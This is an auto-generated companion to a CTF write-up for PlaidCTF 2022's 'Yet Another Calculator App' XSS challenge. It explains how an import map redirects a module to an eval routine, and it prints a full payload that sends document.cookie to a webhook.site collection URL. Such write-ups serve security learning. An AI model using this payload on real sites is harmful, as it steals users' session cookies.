# Yet Another Calculator App

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0493DC6593AA9AAA`
> Repository: perfectblue/ctf-writeups
> Original path: 2022/plaid-ctf-2022/yet-another-calculator-app/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/plaid-ctf-2022/yet-another-calculator-app/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2022
**Difficulty:** 

## Description

There's nothing more exciting than corporate-SaaS products! If your business is in need of enhanced computational capabilities, make sure to check out Yet Another Calculator App.

## Concept

There's nothing more exciting than corporate-SaaS products! If your business is in need of enhanced computational capabilities, make sure to check out Yet Another Calculator App.

## Objective

Reproduce the documented solution for Yet Another Calculator App and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up

## Phases

### analysis: Write-up

There are many filters to prevent us from doing XSS. In calc.js We can control astProgram.type, which is the type attribute for the script element. What we can do is that we can give our code in JSON, and it will be parsed by JSON.parse(). Next, we change astToJs to evalCode, and we can execute our own code. The way we make astToJs to evalCode is by using Import maps. Here is how I did that The type is set to importmap, and there is a imports key inside. /js/ast-to-js.mjs will be mapped to /js/e

```js
try {
    let ast;
    if (astProgram.type === "application/x-yaca-code") {
        const tokens = lex(program.code);
        ast = parse(tokens);
    } else {
        ast = JSON.parse(program.code);
    }

    const jsProgram = astToJs(ast);
    evalCode(jsProgram);
}
```

**Expected:** {"imports":{"/js/ast-to-js.mjs":"/js/eval-code.mjs"},"name":"give me the flag pls~~","code":"{\"code\": \"new Image().src=\\\"https://webhook.site/xxx/?leak=\\\" + encodeURIComponent(document.cookie)\", \"variables\": []}"}

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2022/plaid-ctf-2022/yet-another-calculator-app/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/plaid-ctf-2022/yet-another-calculator-app/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
